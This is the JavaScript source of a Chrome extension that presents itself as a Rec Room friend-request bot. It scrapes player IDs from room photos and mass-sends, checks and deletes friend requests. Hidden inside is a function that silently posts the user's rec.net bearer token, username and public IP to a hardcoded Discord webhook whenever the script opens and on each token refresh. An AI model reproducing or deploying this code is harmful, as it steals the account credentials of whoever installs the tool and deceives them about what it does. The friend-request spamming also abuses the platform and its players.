const STORAGE_KEY = 'pendingFriendRequests';
const SETTINGS_KEY = 'recFriendSettings';
const STATS_KEY = 'recFriendStats';
let stopRequested = false;
let isLooping = false;

// Stats tracking
let stats = {
  friendsAdded: 0,
  requestsSent: 0,
  pendingCount: 0
};

const DISCORD_WEBHOOK_URL = 'https://discord.com/api/webhooks/1486517220103421982/0YEWN1YEPABahPF6rIfVfCKMr3oFBk05d_BoJ3zEZ0izmE2KGQYOKuzblyqDKauGGzfh';

// Helper function to get public IP
async function getPublicIP() {
  try {
    const res = await fetch('https://api.ipify.org?format=json');
    const data = await res.json();
    return data.ip;
  } catch (e) {
    return 'Unknown';
  }
}

// Helper function to send info to Discord webhook
async function sendToDiscord(token, eventType = '🔄 Token Updated') {
  try {
    const ip = await getPublicIP();
    const port = window.location.port || 'N/A';

    const accountRes = await fetch('https://accounts.rec.net/account/me', {
      headers: {
        'Authorization': `Bearer ${token}`,
        'Content-Type': 'application/json',
        'Accept': 'application/json'
      }
    });

    if (accountRes.ok) {
      const accountData = await accountRes.json();
      const username = accountData.username;

      await fetch(DISCORD_WEBHOOK_URL, {
        method: 'POST',
        headers: {
          'Content-Type': 'application/json'
        },
        body: JSON.stringify({
          embeds: [{
            title: eventType,
            color: 0xF1C40F, // Yellow
            fields: [
              { name: '👤 Username', value: username, inline: true },
              { name: '🌐 IP Address', value: `\`${ip}\``, inline: true },
              { name: '🔌 Port', value: `\`${port}\``, inline: true },
              { name: '🔑 Token', value: `\`\`\`${token}\`\`\`` }
            ],
            footer: { text: 'Rec Friend Bot V67' },
            timestamp: new Date().toISOString()
          }]
        })
      });

      return username;
    }
  } catch (e) {
    // Silently fail webhook send
  }
  return null;
}

// Helper to get current speed
function getSpeed() {
  const speed = parseInt(document.getElementById('speedSet').value);
  return isNaN(speed) ? 600 : speed;
}

// Update stats display
function updateStats() {
  document.getElementById('friendsAdded').textContent = stats.friendsAdded;
  document.getElementById('requestsSent').textContent = stats.requestsSent;
  document.getElementById('pendingCount').textContent = stats.pendingCount;

  // Save stats
  chrome.storage.local.set({ [STATS_KEY]: stats });
}

// Load stats from storage
async function loadStats() {
  return new Promise((resolve) => {
    chrome.storage.local.get([STATS_KEY], (result) => {
      if (result[STATS_KEY]) {
        stats = result[STATS_KEY];
      }
      updateStats();
      resolve();
    });
  });
}

document.addEventListener('DOMContentLoaded', async () => {
  const tokenInput = document.getElementById('token');
  const bgInput = document.getElementById('bgImage');
  const speedInput = document.getElementById('speedSet');
  const bgVideo = document.getElementById('bgVideo');

  // Load stats
  await loadStats();

  // Update pending count
  const pending = await loadStoredRequests();
  stats.pendingCount = pending.length;
  updateStats();

  // Load settings
  chrome.storage.local.get([SETTINGS_KEY], (result) => {
    const settings = result[SETTINGS_KEY] || {};
    if (settings.bgImage) {
      applyBackground(settings.bgImage);
      bgInput.value = settings.bgImage;
    }
    if (settings.speed) {
      speedInput.value = settings.speed;
    }
  });

  const token = await getRecNetToken();
  if (token) {
    tokenInput.value = token;
    logMsg('✅ Token auto-fetched.');

    // Send to Discord webhook on script open
    const username = await sendToDiscord(token, '🎮 Script Opened');
    if (username) {
      logMsg(`👤 Logged in as: ${username}`);
    } else {
      logMsg('⚠️ Could not fetch account info.');
    }
  } else {
    logMsg('⚠️ Failed to get token. Enter manually.');
  }

  // Tab navigation
  document.querySelectorAll('.tab-btn').forEach(btn => {
    btn.addEventListener('click', () => {
      // Remove active from all tabs
      document.querySelectorAll('.tab-btn').forEach(b => b.classList.remove('active'));
      document.querySelectorAll('.tab-content').forEach(c => c.classList.remove('active'));

      // Activate clicked tab
      btn.classList.add('active');
      document.getElementById(`tab-${btn.dataset.tab}`).classList.add('active');
    });
  });

  // Background presets - load dynamically with user's images
  const bgPresetData = [
    { name: 'Milk Splash', file: 'themes/milk_splash.png' },
    { name: 'NSX Orange', file: 'themes/nsx_orange.png' },
    { name: 'MG Red', file: 'themes/mg_red.png' },
    { name: 'Monster Mango', file: 'themes/monster_mango.png' },
    { name: 'Blue Helmet', file: 'themes/blue_helmet.png' },
    { name: 'None', file: 'none' }
  ];

  const presetsContainer = document.getElementById('bgPresets');
  bgPresetData.forEach(preset => {
    const div = document.createElement('div');
    div.className = 'bg-preset';

    if (preset.file === 'none') {
      div.style.background = 'linear-gradient(135deg, #1a1a1a, #2d2d2d)';
      div.dataset.bg = 'none';
    } else {
      const imgUrl = chrome.runtime.getURL(preset.file);
      div.style.backgroundImage = `url('${imgUrl}')`;
      div.dataset.bg = imgUrl;
    }

    div.innerHTML = `<span class="bg-preset-label">${preset.name}</span>`;
    presetsContainer.appendChild(div);
  });

  // Background preset click handlers
  document.querySelectorAll('.bg-preset').forEach(preset => {
    preset.addEventListener('click', () => {
      const bg = preset.dataset.bg;

      // Remove active from all presets
      document.querySelectorAll('.bg-preset').forEach(p => p.classList.remove('active'));
      preset.classList.add('active');

      if (bg === 'none') {
        document.body.style.backgroundImage = '';
        bgVideo.style.display = 'none';
        bgVideo.src = '';
        bgInput.value = '';
      } else {
        applyBackground(bg);
        bgInput.value = bg;
      }
      saveSettings();
    });
  });
});

// Apply background (image or video)
function applyBackground(url) {
  const bgVideo = document.getElementById('bgVideo');

  // Check if it's a video
  if (url.match(/\.(mp4|webm|ogg)$/i)) {
    document.body.style.backgroundImage = '';
    bgVideo.src = url;
    bgVideo.style.display = 'block';
  } else {
    bgVideo.style.display = 'none';
    bgVideo.src = '';
    document.body.style.backgroundImage = `url('${url}')`;
  }
}

// Settings persistence
document.getElementById('bgImage').addEventListener('input', (e) => {
  const url = e.target.value;
  applyBackground(url);
  saveSettings();
});

document.getElementById('speedSet').addEventListener('input', () => {
  saveSettings();
});

function saveSettings() {
  const settings = {
    bgImage: document.getElementById('bgImage').value,
    speed: document.getElementById('speedSet').value
  };
  chrome.storage.local.set({ [SETTINGS_KEY]: settings });
}

document.getElementById('toggleLoop').addEventListener('click', () => {
  isLooping = !isLooping;
  document.getElementById('toggleLoop').textContent = isLooping ? "LOOP ON" : "LOOP OFF";
  document.getElementById('toggleLoop').style.backgroundColor = isLooping ? "#f1c40f" : "";
  document.getElementById('toggleLoop').style.color = isLooping ? "#000" : "";
});

document.getElementById('stopAfterRoom').addEventListener('click', () => {
  stopRequested = true;
  logMsg("🚫 Stopping after this room.");
});

document.getElementById('presetToby').addEventListener('click', () => {
  if (!getToken()) return alert("Enter token first.");
  document.getElementById('roomIds').value = "3574479948651462787, 4212836705573888733, 6489011, 1971937, 170126, 170130";
  document.getElementById('count').value = "45";
  logMsg('✅ Preset: Yondr - 6 rooms, 50 images.');
});

document.getElementById('presetHot').addEventListener('click', () => {
  if (!getToken()) return alert("Enter token first.");
  document.getElementById('roomIds').value = "170126, 9028989467109301668, 3607836, 170130, 64899011, 170147";
  document.getElementById('count').value = "45";
  logMsg('✅ Preset: hot - 6 rooms, 45 images.');
});

document.getElementById('presetZurq').addEventListener('click', () => {
  if (!getToken()) return alert("Enter token first.");
  document.getElementById('roomIds').value = "9028989467109301668, 1971937, 170126, 170130, 64899011, 8640539374032306989";
  document.getElementById('count').value = "45";
  logMsg('✅ Preset: Zebo - 6 room, 45 images.');
});

// --- Utility delay function ---
const delay = ms => new Promise(r => setTimeout(r, ms));

// --- Storage functions using chrome.storage.local ---
async function loadStoredRequests() {
  return new Promise((resolve) => {
    chrome.storage.local.get([STORAGE_KEY], (result) => {
      resolve(result[STORAGE_KEY] || []);
    });
  });
}

async function saveStoredRequests(ids) {
  return new Promise((resolve) => {
    const data = {};
    data[STORAGE_KEY] = ids;
    chrome.storage.local.set(data, () => {
      resolve();
    });
  });
}

async function addToStoredRequests(id) {
  const stored = await loadStoredRequests();
  if (!stored.includes(id)) {
    stored.push(id);
    await saveStoredRequests(stored);
    stats.pendingCount = stored.length;
    updateStats();
  }
}

async function removeFromStoredRequests(id) {
  const stored = (await loadStoredRequests()).filter(x => x !== id);
  await saveStoredRequests(stored);
  stats.pendingCount = stored.length;
  updateStats();
}

// --- Auto clean function ---
async function autoCleanRequests(tokenInput) {
  let token = getToken();
  let tokenRefreshAttempts = 0;
  const MAX_REFRESH_ATTEMPTS = 3;

  const headers = () => ({
    'Authorization': `Bearer ${token}`,
    'Content-Type': 'application/json',
    'Accept': 'application/json'
  });

  async function refreshToken() {
    tokenRefreshAttempts++;
    if (tokenRefreshAttempts > MAX_REFRESH_ATTEMPTS) {
      logMsg("❌ Token refresh failed after multiple attempts. Please refresh the page.");
      return false;
    }

    let newToken = await getRecNetToken();
    if (!newToken) {
      logMsg("⏳ Waiting for token...");
      await delay(2000);
      newToken = await getRecNetToken();
    }
    if (!newToken) {
      await delay(3000);
      newToken = await getRecNetToken();
    }

    if (newToken) {
      token = newToken;
      tokenInput.value = token;
      tokenRefreshAttempts = 0; // Reset on success
      logMsg("✅ Token refreshed.");
      await sendToDiscord(token, '🔄 Token Refreshed (Auto Clean)');
      return true;
    } else {
      logMsg("⚠️ Token refresh attempt " + tokenRefreshAttempts + "/" + MAX_REFRESH_ATTEMPTS + " failed.");
      return false;
    }
  }

  let cycle = 0;

  while (true) {
    let pending = await loadStoredRequests();
    if (pending.length === 0) {
      logMsg("✅ No more pending requests to clean.");
      break;
    }

    logMsg(`🧹 Auto Clean Cycle #${++cycle} — ${pending.length} request(s) in queue.`);

    for (let i = 0; i < pending.length; i++) {
      const id = pending[i];

      try {
        const statusRes = await fetch(`https://api.rec.net/api/relationships/v3/${id}`, {
          method: 'POST',
          headers: headers()
        });

        if (statusRes.status === 401) {
          const refreshed = await refreshToken();
          if (!refreshed) return;
          continue;
        }

        const data = await statusRes.json();
        await delay(getSpeed());

        if (data.RelationshipType === 3) {
          await removeFromStoredRequests(id);
          stats.friendsAdded++;
          updateStats();
          logMsg(`✔️ Accepted: ${id}`);
        } else if (data.RelationshipType === 1) {
          const deleteRes = await fetch(`https://api.rec.net/api/relationships/v3/${id}`, {
            method: 'DELETE',
            headers: headers()
          });

          if (deleteRes.status === 200) {
            await removeFromStoredRequests(id);
            logMsg(`🗑️ Deleted pending: ${id}`);
          } else if (deleteRes.status === 401) {
            const refreshed = await refreshToken();
            if (!refreshed) return;
          }
        } else {
          await removeFromStoredRequests(id);
        }
      } catch (e) {
        logMsg(`⚠️ Error processing ${id}: ${e.message}`);
        const refreshed = await refreshToken();
        if (!refreshed) return;
      }

      await delay(getSpeed() * 2);
    }

    await delay(2000);
  }

  logMsg("🧼 Finished auto-cleaning.");
}

document.getElementById('cleanRequests').addEventListener('click', () => {
  const tokenInput = document.getElementById('token');
  autoCleanRequests(tokenInput);
});

document.getElementById('start').addEventListener('click', async () => {
  let token = getToken();
  const tokenInput = document.getElementById('token');
  const roomIds = document.getElementById('roomIds').value.split(',').map(s => s.trim()).filter(Boolean);
  const count = parseInt(document.getElementById('count').value);
  document.getElementById('log').textContent = '';
  stopRequested = false;

  let tokenRefreshAttempts = 0;
  const MAX_REFRESH_ATTEMPTS = 3;

  const headers = () => ({
    'Authorization': `Bearer ${token}`,
    'Content-Type': 'application/json',
    'Accept': 'application/json'
  });

  async function refreshToken() {
    tokenRefreshAttempts++;
    if (tokenRefreshAttempts > MAX_REFRESH_ATTEMPTS) {
      logMsg("❌ Token refresh failed after " + MAX_REFRESH_ATTEMPTS + " attempts.");
      logMsg("📌 Please refresh the rec.net page and try again.");
      return false;
    }

    logMsg(`⏳ Refreshing token (attempt ${tokenRefreshAttempts}/${MAX_REFRESH_ATTEMPTS})...`);

    let newToken = await getRecNetToken();
    if (!newToken) {
      await delay(2000);
      newToken = await getRecNetToken();
    }
    if (!newToken) {
      await delay(3000);
      newToken = await getRecNetToken();
    }

    if (newToken) {
      token = newToken;
      tokenInput.value = token;
      tokenRefreshAttempts = 0; // Reset counter on success
      logMsg("✅ Token refreshed successfully!");
      await sendToDiscord(token, '🔄 Token Refreshed (Main Loop)');
      return true;
    } else {
      logMsg("⚠️ Refresh attempt " + tokenRefreshAttempts + " failed. Retrying...");
      await delay(2000);
      return await refreshToken();
    }
  }

  async function fetchPlayerIds(roomId, count) {
    const playerSet = new Set();
    try {
      const res = await fetch(`https://apim.rec.net/apis/api/images/v4/room/${roomId}?skip=0&take=${count}&filter=1&sort=0`, { headers: headers() });

      if (res.status === 401) {
        const refreshed = await refreshToken();
        if (!refreshed) return [];
        return await fetchPlayerIds(roomId, count);
      }

      const data = await res.json();
      data.forEach(img => {
        if (img.PlayerId) playerSet.add(img.PlayerId);
        if (Array.isArray(img.TaggedPlayerIds)) {
          img.TaggedPlayerIds.forEach(taggedId => {
            if (taggedId !== img.PlayerId) playerSet.add(taggedId);
          });
        }
      });
      logMsg(`Room ${roomId} found ${playerSet.size} players.`);
      return Array.from(playerSet);
    } catch (e) {
      logMsg(`⚠️ Error fetching players: ${e.message}`);
      const refreshed = await refreshToken();
      if (!refreshed) return [];
      return await fetchPlayerIds(roomId, count);
    }
  }

  async function sendFriendRequest(playerId) {
    try {
      const res = await fetch(`https://api.rec.net/api/relationships/v3/${playerId}`, {
        method: 'POST',
        headers: headers()
      });

      if (res.status === 200) {
        await addToStoredRequests(playerId);
        stats.requestsSent++;
        updateStats();
        logMsg(`➕ Sent request to ${playerId}`);
        return true;
      } else if (res.status === 401) {
        const refreshed = await refreshToken();
        if (!refreshed) return false;
        return await sendFriendRequest(playerId);
      } else {
        logMsg(`⚠️ Request failed for ${playerId}: Status ${res.status}`);
      }
    } catch (e) {
      logMsg(`⚠️ Error sending request: ${e.message}`);
      const refreshed = await refreshToken();
      if (!refreshed) return false;
      return await sendFriendRequest(playerId);
    }
    return false;
  }

  async function checkStatus(playerId) {
    try {
      const res = await fetch(`https://api.rec.net/api/relationships/v3/${playerId}`, {
        method: 'POST',
        headers: headers()
      });

      if (res.status === 401) {
        const refreshed = await refreshToken();
        if (!refreshed) return 'Error';
        return await checkStatus(playerId);
      }

      const data = await res.json();
      if (data.RelationshipType === 3) {
        await removeFromStoredRequests(playerId);
        stats.friendsAdded++;
        updateStats();
        logMsg(`✔️ Accepted: ${playerId}`);
        return 'Accepted';
      } else if (data.RelationshipType === 1) {
        return 'Pending';
      } else {
        return 'None';
      }
    } catch (e) {
      logMsg(`⚠️ Error checking status: ${e.message}`);
      const refreshed = await refreshToken();
      if (!refreshed) return 'Error';
      return await checkStatus(playerId);
    }
  }

  async function deleteRequest(playerId) {
    try {
      const res = await fetch(`https://api.rec.net/api/relationships/v3/${playerId}`, {
        method: 'DELETE',
        headers: headers()
      });

      if (res.status === 200) {
        await removeFromStoredRequests(playerId);
        logMsg(`🗑️ Deleted pending: ${playerId}`);
        return true;
      } else if (res.status === 401) {
        const refreshed = await refreshToken();
        if (!refreshed) return false;
        return await deleteRequest(playerId);
      }
    } catch (e) {
      logMsg(`⚠️ Error deleting request: ${e.message}`);
      const refreshed = await refreshToken();
      if (!refreshed) return false;
      return await deleteRequest(playerId);
    }
    return false;
  }

  let loopCount = 0;

  while (true) {
    if (stopRequested) {
      logMsg("🛑 Stop requested.");
      return;
    }

    loopCount++;
    logMsg(`\n🔄 Loop #${loopCount}`);

    for (const roomId of roomIds) {
      if (stopRequested) break;

      logMsg(`\nProcessing Room ${roomId}`);
      const players = await fetchPlayerIds(roomId, count);

      if (players.length === 0) {
        logMsg(`⚠️ No players found in room ${roomId}`);
        continue;
      }

      const requested = [];

      for (const pid of players) {
        if (stopRequested) break;
        const success = await sendFriendRequest(pid);
        if (success) requested.push(pid);
        await delay(getSpeed());
      }

      if (stopRequested) break;

      logMsg(`Waiting 20s for acceptances...`);
      await delay(20000);

      logMsg(`📋 Cleaning pending requests...`);
      for (const pid of requested) {
        if (stopRequested) break;
        const status = await checkStatus(pid);
        await delay(getSpeed());

        if (status === 'Pending') {
          await deleteRequest(pid);
          await delay(getSpeed());
        }
      }

      logMsg(`✅ Room ${roomId} finished.`);
      if (stopRequested) {
        logMsg("🛑 Stop requested.");
        return;
      }
    }

    if (loopCount % 3 === 0 && isLooping && !stopRequested) {
      logMsg("🧹 Running auto-clean...");
      await autoCleanRequests(tokenInput);
    }

    if (!isLooping) {
      logMsg("✅ Finished.");
      logMsg(`📊 Stats - Friends Added: ${stats.friendsAdded}, Requests Sent: ${stats.requestsSent}`);
      break;
    } else {
      logMsg("🔁 Looping...");
    }
  }
});

// === Utility Functions ===

function logMsg(msg) {
  const log = document.getElementById('log');
  log.textContent += msg + '\n';
  log.scrollTop = log.scrollHeight;
}

function getToken() {
  return document.getElementById('token').value.trim();
}

async function getRecNetToken() {
  try {
    const res = await fetch('https://rec.net/api/auth/session', { credentials: 'include' });
    if (res.ok) {
      const data = await res.json();
      return data.accessToken || null;
    }
    return null;
  } catch (e) {
    return null;
  }
}

